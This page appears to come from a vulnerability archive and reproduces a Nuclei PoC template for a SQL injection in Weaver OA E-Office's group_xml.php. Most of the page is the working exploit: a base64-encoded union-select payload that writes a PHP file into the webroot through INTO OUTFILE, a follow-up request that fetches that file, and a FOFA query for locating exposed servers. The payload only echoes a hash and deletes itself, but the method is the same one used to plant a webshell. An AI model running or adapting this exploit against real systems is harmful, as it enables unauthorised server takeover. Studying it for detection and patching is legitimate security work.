---
title: 'weaver-group-xml-sqli: OA E-Office group_xml.php - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: weaver
product: OA E-Office
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/weaver-group-xml-sqli.yaml
biupoc_url: https://poc.biu.life/ti/TIzuY5wzCgO_LTR-LBatof_sKsaIusqb9s9hW7UPOrIDGNsDg1GMqNTlspgra2hwSU1Hnba5CjQcvsk4V2juIBUa0W-OCVtc_BMbl8ECJQraBQk
references:
- https://peiqi.wgpsec.org/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Office%20group_xml.php%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
- https://stack.chaitin.com/vuldb/detail/29142638-9167-48cd-ad19-8e2e56feb8ac
- https://qkl.seebug.org/vuldb/ssvid-92312
- https://cn-sec.com/archives/1458845.html
- https://github.com/Threekiii/Awesome-POC
- https://www.gzpt.edu.cn/xxzx/info/1150/1220.htm
---

# weaver-group-xml-sqli: OA E-Office group_xml.php - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/TIzuY5wzCgO_LTR-LBatof_sKsaIusqb9s9hW7UPOrIDGNsDg1GMqNTlspgra2hwSU1Hnba5CjQcvsk4V2juIBUa0W-OCVtc_BMbl8ECJQraBQk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：OA E-Office
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is a SQL injection vulnerability in the Panwei OA E-Office group_xml.php file. Through the vulnerability, an attacker can write to the Webshell file to obtain server permissions.

## PoC

```yaml
id: weaver-group-xml-sqli

info:
  name: OA E-Office group_xml.php - SQL Injection
  author: SleepingBag945
  severity: critical
  description: |
    There is a SQL injection vulnerability in the Panwei OA E-Office group_xml.php file. Through the vulnerability, an attacker can write to the Webshell file to obtain server permissions.
  reference:
    - http://wiki.peiqi.tech/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Office%20group_xml.php%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
    - https://github.com/PeiQi0/PeiQi-WIKI-Book/blob/main/docs/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Office%20group_xml.php%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
  classification:
    cpe: cpe:2.3:a:weaver:e-office:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 2
    vendor: weaver
    product: e-office
    fofa-query: app="泛微-EOffice"
  tags: weaver,e-office,oa,sqli,vuln
variables:
  filename: "{{to_lower(rand_base(5))}}"
  string: "weaver-group-xml-sqli"
  payload: "[group]:[1]|[groupid]:[1 union select '<?php echo md5(\"{{string}}\");unlink(__FILE__);?>',2,3,4,5,6,7,8 into outfile '../webroot/{{filename}}.php']"

http:
  - raw:
      - |
        GET /inc/group_user_list/group_xml.php?par={{base64(payload)}} HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded
      - |
        GET /{{filename}}.php HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: word
        part: body_2
        words:
          - '{{md5(string)}}'

      - type: status
        status:
          - 200
# digest: 490a0046304402202c3356eddb946973a2e1f032f0ca66ac27826684f8e3257df3d1133fc4ddad9d0220786700290ba89f7e450b1bbeb7629bf8dfca00305a9877eb1e3b9bc7926ef592:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_weaver-group-xml-sqli-oa-e-office-group-xml-php-sql-injection.yaml`](../../pocs/2025/2025_weaver-group-xml-sqli-oa-e-office-group-xml-php-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/weaver-group-xml-sqli.yaml
- https://peiqi.wgpsec.org/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Office%20group_xml.php%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
- https://stack.chaitin.com/vuldb/detail/29142638-9167-48cd-ad19-8e2e56feb8ac
- https://qkl.seebug.org/vuldb/ssvid-92312
- https://cn-sec.com/archives/1458845.html
- https://github.com/Threekiii/Awesome-POC
- https://www.gzpt.edu.cn/xxzx/info/1150/1220.htm
